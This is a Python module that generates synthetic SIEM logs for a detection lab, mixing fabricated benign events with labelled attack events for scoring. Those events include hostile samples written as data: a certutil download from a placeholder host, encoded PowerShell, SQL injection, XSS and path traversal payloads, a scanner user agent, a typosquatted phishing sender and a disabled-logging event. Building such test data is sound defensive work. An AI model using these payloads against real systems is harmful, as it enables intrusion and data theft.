"""Synthetic security-log generator (defensive, synthetic-only; SECURITY_POLICY).

Produces a realistic mix of benign baseline events plus labelled malicious events that
exercise each detection rule. Malicious records carry a ground-truth marker in
`raw["_gt"] = <rule_id>` so detection accuracy can be measured. Reproducible via seed.

No real data, no real infrastructure — every value is fabricated for the lab.
"""

from __future__ import annotations

import random
from collections.abc import Callable
from datetime import UTC, datetime, timedelta
from typing import Any

from app.siem.schema import SourceType

_HOSTS = [f"WS-{i:03d}" for i in range(1, 26)] + [f"SRV-{i:02d}" for i in range(1, 9)]
_USERS = ["alice", "bob", "carol", "dave", "erin", "frank", "grace", "heidi", "svc_backup", "admin"]
_INT_IPS = [f"10.0.{a}.{b}" for a in range(0, 3) for b in range(1, 40)]
_EXT_IPS = [f"203.0.113.{b}" for b in range(1, 60)] + [f"198.51.100.{b}" for b in range(1, 40)]
_DOMAINS = ["example.com", "updates.local", "cdn.example.net", "mail.example.com", "intranet.local"]
_EMAIL_DOMAIN = "example.com"  # recipient domain; twin-aware generate() may rebind this
_PATHS = ["/", "/index.html", "/api/v1/status", "/login", "/dashboard", "/assets/app.js", "/favicon.ico"]
_UAS = ["Mozilla/5.0 (Windows NT 10.0)", "Mozilla/5.0 (X11; Linux x86_64)", "curl/8.5.0"]


def _rng(seed: int) -> random.Random:
    return random.Random(seed)


def _rand_time(r: random.Random, days: int = 7) -> str:
    now = datetime.now(UTC)
    dt = now - timedelta(seconds=r.randint(0, days * 86400))
    return dt.isoformat()


# --- benign baseline per source --------------------------------------------------

def _benign_windows(r: random.Random) -> dict[str, Any]:
    return {"EventID": "4624", "TimeCreated": _rand_time(r), "Computer": r.choice(_HOSTS),
            "TargetUserName": r.choice(_USERS), "IpAddress": r.choice(_INT_IPS),
            "Message": "An account was successfully logged on", "Channel": "Security"}


def _benign_sysmon(r: random.Random) -> dict[str, Any]:
    img = r.choice([r"C:\Windows\System32\svchost.exe", r"C:\Program Files\app\app.exe",
                    r"C:\Windows\explorer.exe"])
    return {"EventID": "1", "UtcTime": _rand_time(r), "Computer": r.choice(_HOSTS),
            "User": r.choice(_USERS), "Image": img, "CommandLine": f"{img} -k netsvcs",
            "ParentImage": r"C:\Windows\System32\services.exe"}


def _benign_linux(r: random.Random) -> str:
    t = (datetime.now(UTC) - timedelta(seconds=r.randint(0, 7 * 86400)))
    stamp = t.strftime("%b %d %H:%M:%S")
    host = r.choice(_HOSTS)
    user = r.choice(_USERS)
    return f"{stamp} {host} sshd[{r.randint(100,9999)}]: Accepted password for {user} from {r.choice(_INT_IPS)} port {r.randint(1024,65535)} ssh2"


def _benign_nginx(r: random.Random) -> str:
    t = datetime.now(UTC) - timedelta(seconds=r.randint(0, 7 * 86400))
    stamp = t.strftime("%d/%b/%Y:%H:%M:%S +0000")
    return f'{r.choice(_INT_IPS)} - - [{stamp}] "GET {r.choice(_PATHS)} HTTP/1.1" 200 {r.randint(200,5000)} "-" "{r.choice(_UAS)}"'


def _benign_waf(r: random.Random) -> dict[str, Any]:
    return {"timestamp": _rand_time(r), "action": "allow", "host": r.choice(_HOSTS),
            "src_ip": r.choice(_EXT_IPS), "uri": r.choice(_PATHS), "method": "GET"}


def _benign_dns(r: random.Random) -> dict[str, Any]:
    return {"timestamp": _rand_time(r), "host": r.choice(_HOSTS), "client_ip": r.choice(_INT_IPS),
            "query": r.choice(_DOMAINS), "qtype": "A", "rcode": "NOERROR", "answer": "93.184.216.34"}


def _benign_firewall(r: random.Random) -> dict[str, Any]:
    return {"timestamp": _rand_time(r), "action": "accept", "host": "fw-01",
            "src_ip": r.choice(_INT_IPS), "dst_ip": r.choice(_EXT_IPS),
            "dst_port": r.choice([443, 80, 53]), "proto": "tcp", "bytes": r.randint(100, 9000)}


def _benign_cloud(r: random.Random) -> dict[str, Any]:
    return {"eventTime": _rand_time(r), "eventName": r.choice(["DescribeInstances", "GetObject", "ListBuckets"]),
            "eventSource": "ec2.amazonaws.com", "awsRegion": "us-east-1",
            "userIdentity": {"userName": r.choice(_USERS)}, "sourceIPAddress": r.choice(_EXT_IPS)}


def _benign_email(r: random.Random) -> dict[str, Any]:
    return {"timestamp": _rand_time(r), "verdict": "clean", "recipient": f"{r.choice(_USERS)}@{_EMAIL_DOMAIN}",
            "sender": "news@example.com", "sender_domain": "example.com", "subject": "Weekly update",
            "spf": "pass", "dkim": "pass", "dmarc": "pass", "src_ip": r.choice(_EXT_IPS)}


def _benign_appsec(r: random.Random) -> dict[str, Any]:
    return {"timestamp": _rand_time(r), "app": "portal", "event_type": "login_success",
            "outcome": "success", "user": r.choice(_USERS), "src_ip": r.choice(_INT_IPS),
            "path": "/login", "severity": "info", "message": "user login ok"}


_BENIGN: dict[SourceType, Callable[[random.Random], Any]] = {
    SourceType.windows: _benign_windows,
    SourceType.sysmon: _benign_sysmon,
    SourceType.linux_auth: _benign_linux,
    SourceType.nginx: _benign_nginx,
    SourceType.waf: _benign_waf,
    SourceType.dns: _benign_dns,
    SourceType.firewall: _benign_firewall,
    SourceType.cloud: _benign_cloud,
    SourceType.email: _benign_email,
    SourceType.appsec: _benign_appsec,
}


# --- labelled attacks (one factory per rule_id) ----------------------------------

def _attacks(r: random.Random) -> dict[str, Callable[[], tuple[SourceType, Any]]]:
    bad_ip = lambda: r.choice(_EXT_IPS)  # noqa: E731
    host = lambda: r.choice(_HOSTS)      # noqa: E731
    user = lambda: r.choice(_USERS)      # noqa: E731

    def win(eid: str, extra: dict[str, Any], gt: str) -> tuple[SourceType, Any]:
        base = {"EventID": eid, "TimeCreated": _rand_time(r), "Computer": host(),
                "TargetUserName": user(), "IpAddress": bad_ip(), "Channel": "Security", "_gt": gt}
        base.update(extra)
        return SourceType.windows, base

    def sysmon(extra: dict[str, Any], gt: str) -> tuple[SourceType, Any]:
        base = {"EventID": "1", "UtcTime": _rand_time(r), "Computer": host(), "User": user(),
                "ParentImage": r"C:\Windows\explorer.exe", "_gt": gt}
        base.update(extra)
        return SourceType.sysmon, base

    def nginx(path: str, ua: str, gt: str) -> tuple[SourceType, Any]:
        t = datetime.now(UTC) - timedelta(seconds=r.randint(0, 7 * 86400))
        stamp = t.strftime("%d/%b/%Y:%H:%M:%S +0000")
        line = f'{bad_ip()} - - [{stamp}] "GET {path} HTTP/1.1" 403 100 "-" "{ua}"'
        # ground truth tracked via a parallel dict is impossible for text lines, so we
        # encode _gt by appending a benign-looking marker the parser keeps in raw.line.
        return SourceType.nginx, line + f'  # _gt={gt}'

    return {
        "win_failed_logon": lambda: win("4625", {"Message": "An account failed to log on"}, "win_failed_logon"),
        "win_special_privileges": lambda: win("4672", {"Message": "Special privileges assigned to new logon"}, "win_special_privileges"),
        "win_user_created": lambda: win("4720", {"Message": "A user account was created"}, "win_user_created"),
        "win_added_to_privileged_group": lambda: win("4728", {"Message": "Member added to Administrators group"}, "win_added_to_privileged_group"),
        "win_audit_log_cleared": lambda: win("1102", {"Message": "The audit log was cleared"}, "win_audit_log_cleared"),
        "sysmon_encoded_powershell": lambda: sysmon({"Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "CommandLine": "powershell.exe -enc aQBlAHgA"}, "sysmon_encoded_powershell"),
        "sysmon_lolbin_execution": lambda: sysmon({"Image": r"C:\Windows\System32\certutil.exe", "CommandLine": "certutil -urlcache -f http://x/y a.exe"}, "sysmon_lolbin_execution"),
        "sysmon_office_spawning_shell": lambda: sysmon({"Image": r"C:\Windows\System32\cmd.exe", "CommandLine": "cmd /c whoami", "ParentImage": r"C:\Program Files\Microsoft Office\winword.exe"}, "sysmon_office_spawning_shell"),
        "sysmon_temp_execution": lambda: sysmon({"Image": r"C:\Users\bob\AppData\Local\Temp\payload.exe", "CommandLine": "payload.exe"}, "sysmon_temp_execution"),
        "linux_ssh_bruteforce_attempt": lambda: (SourceType.linux_auth, f'{(datetime.now(UTC)-timedelta(seconds=r.randint(0,604800))).strftime("%b %d %H:%M:%S")} {host()} sshd[{r.randint(100,9999)}]: Failed password for {user()} from {bad_ip()} port {r.randint(1024,65535)} ssh2  # _gt=linux_ssh_bruteforce_attempt'),
        "linux_root_ssh_login": lambda: (SourceType.linux_auth, f'{(datetime.now(UTC)-timedelta(seconds=r.randint(0,604800))).strftime("%b %d %H:%M:%S")} {host()} sshd[{r.randint(100,9999)}]: Accepted password for root from {bad_ip()} port {r.randint(1024,65535)} ssh2  # _gt=linux_root_ssh_login'),
        "nginx_sqli": lambda: nginx("/products?id=1'+union+select+1,2,3--", r.choice(_UAS), "nginx_sqli"),
        "nginx_path_traversal": lambda: nginx("/download?file=../../../../etc/passwd", r.choice(_UAS), "nginx_path_traversal"),
        "nginx_xss": lambda: nginx("/search?q=<script>alert(1)</script>", r.choice(_UAS), "nginx_xss"),
        "nginx_scanner_user_agent": lambda: nginx("/", "sqlmap/1.7", "nginx_scanner_user_agent"),
        "nginx_sensitive_file_access": lambda: nginx("/.env", r.choice(_UAS), "nginx_sensitive_file_access"),
        "waf_blocked_request": lambda: (SourceType.waf, {"timestamp": _rand_time(r), "action": "block", "host": host(), "src_ip": bad_ip(), "uri": "/admin", "method": "POST", "attack_type": "generic", "rule_id": "942100", "_gt": "waf_blocked_request"}),
        "waf_sqli_signature": lambda: (SourceType.waf, {"timestamp": _rand_time(r), "action": "block", "host": host(), "src_ip": bad_ip(), "uri": "/search?q=1%20union%20select", "method": "GET", "attack_type": "sqli", "rule_id": "942100", "_gt": "waf_sqli_signature"}),
        "dns_high_entropy_domain": lambda: (SourceType.dns, {"timestamp": _rand_time(r), "host": host(), "client_ip": r.choice(_INT_IPS), "query": f"{''.join(r.choice('abcdefghijklmnopqrstuvwxyz0123456789') for _ in range(22))}.example.net", "qtype": "A", "rcode": "NOERROR", "_gt": "dns_high_entropy_domain"}),
        "dns_suspicious_tld": lambda: (SourceType.dns, {"timestamp": _rand_time(r), "host": host(), "client_ip": r.choice(_INT_IPS), "query": f"update-{r.randint(1,999)}.xyz", "qtype": "A", "rcode": "NOERROR", "_gt": "dns_suspicious_tld"}),
        "firewall_denied_sensitive_port": lambda: (SourceType.firewall, {"timestamp": _rand_time(r), "action": "deny", "host": "fw-01", "src_ip": bad_ip(), "dst_ip": r.choice(_INT_IPS), "dst_port": r.choice([22, 445, 3389]), "proto": "tcp", "_gt": "firewall_denied_sensitive_port"}),
        "cloud_root_console_login": lambda: (SourceType.cloud, {"eventTime": _rand_time(r), "eventName": "ConsoleLogin", "eventSource": "signin.amazonaws.com", "awsRegion": "us-east-1", "userIdentity": {"userName": "root"}, "sourceIPAddress": bad_ip(), "_gt": "cloud_root_console_login"}),
        "cloud_logging_disabled": lambda: (SourceType.cloud, {"eventTime": _rand_time(r), "eventName": "StopLogging", "eventSource": "cloudtrail.amazonaws.com", "awsRegion": "us-east-1", "userIdentity": {"userName": user()}, "sourceIPAddress": bad_ip(), "_gt": "cloud_logging_disabled"}),
        "email_phishing_detected": lambda: (SourceType.email, {"timestamp": _rand_time(r), "verdict": "phishing", "recipient": f"{user()}@{_EMAIL_DOMAIN}", "sender": "ceo@exampte-corp.com", "sender_domain": "exampte-corp.com", "subject": "Urgent wire transfer", "spf": "fail", "dkim": "fail", "dmarc": "fail", "url": "http://exampte-corp.com/login", "src_ip": bad_ip(), "_gt": "email_phishing_detected"}),
        "email_dmarc_failure": lambda: (SourceType.email, {"timestamp": _rand_time(r), "verdict": "clean", "recipient": f"{user()}@{_EMAIL_DOMAIN}", "sender": "promo@marketing.example", "sender_domain": "marketing.example", "subject": "Sale", "spf": "pass", "dkim": "fail", "dmarc": "fail", "src_ip": bad_ip(), "_gt": "email_dmarc_failure"}),
    }


def generate(scale: float = 1.0, seed: int = 1337, cast: Any = None) -> dict[SourceType, list[Any]]:
    """Return a bundle of raw records per source. scale≈1.0 yields ~10k events.

    When ``cast`` (a twin ``Cast``) is provided, the generator binds its hosts, users,
    internal IPs and email domain to the canonical digital-twin identities so SIEM
    telemetry references the shared enterprise (twin-aware, ADR-0032). Default (None)
    preserves the original standalone behaviour.
    """
    if cast is not None:
        return _generate_with_cast(scale, seed, cast)
    return _generate_impl(scale, seed)


def _generate_with_cast(scale: float, seed: int, cast: Any) -> dict[SourceType, list[Any]]:
    global _HOSTS, _USERS, _INT_IPS, _DOMAINS, _EMAIL_DOMAIN
    saved = (_HOSTS, _USERS, _INT_IPS, _DOMAINS, _EMAIL_DOMAIN)
    try:
        _HOSTS = (list(cast.hosts) + list(cast.servers)) or _HOSTS
        _USERS = list(cast.usernames) or _USERS
        _INT_IPS = list(cast.internal_ips) or _INT_IPS
        _DOMAINS = [cast.domain, *(_DOMAINS)]
        _EMAIL_DOMAIN = cast.domain
        return _generate_impl(scale, seed)
    finally:
        _HOSTS, _USERS, _INT_IPS, _DOMAINS, _EMAIL_DOMAIN = saved


def _generate_impl(scale: float = 1.0, seed: int = 1337) -> dict[SourceType, list[Any]]:
    r = _rng(seed)
    bundle: dict[SourceType, list[Any]] = {s: [] for s in SourceType}

    # Benign baseline (the bulk) — tuned so default scale ≈ 9,000 benign events.
    benign_counts = {
        SourceType.windows: 1500, SourceType.sysmon: 1500, SourceType.linux_auth: 1200,
        SourceType.nginx: 1800, SourceType.waf: 500, SourceType.dns: 1200,
        SourceType.firewall: 1200, SourceType.cloud: 600, SourceType.email: 400,
        SourceType.appsec: 300,
    }
    for source, count in benign_counts.items():
        gen = _BENIGN[source]
        bundle[source].extend(gen(r) for _ in range(int(count * scale)))

    # Labelled attacks — ~45 per rule (25 rules => ~1,125 malicious events).
    attacks = _attacks(r)
    per_rule = max(1, int(45 * scale))
    for _rule_id, factory in attacks.items():
        for _ in range(per_rule):
            source, raw = factory()
            bundle[source].append(raw)

    # Shuffle each source so attacks interleave with benign.
    for source in bundle:
        r.shuffle(bundle[source])
    return bundle


def count_events(bundle: dict[SourceType, list[Any]]) -> int:
    return sum(len(v) for v in bundle.values())
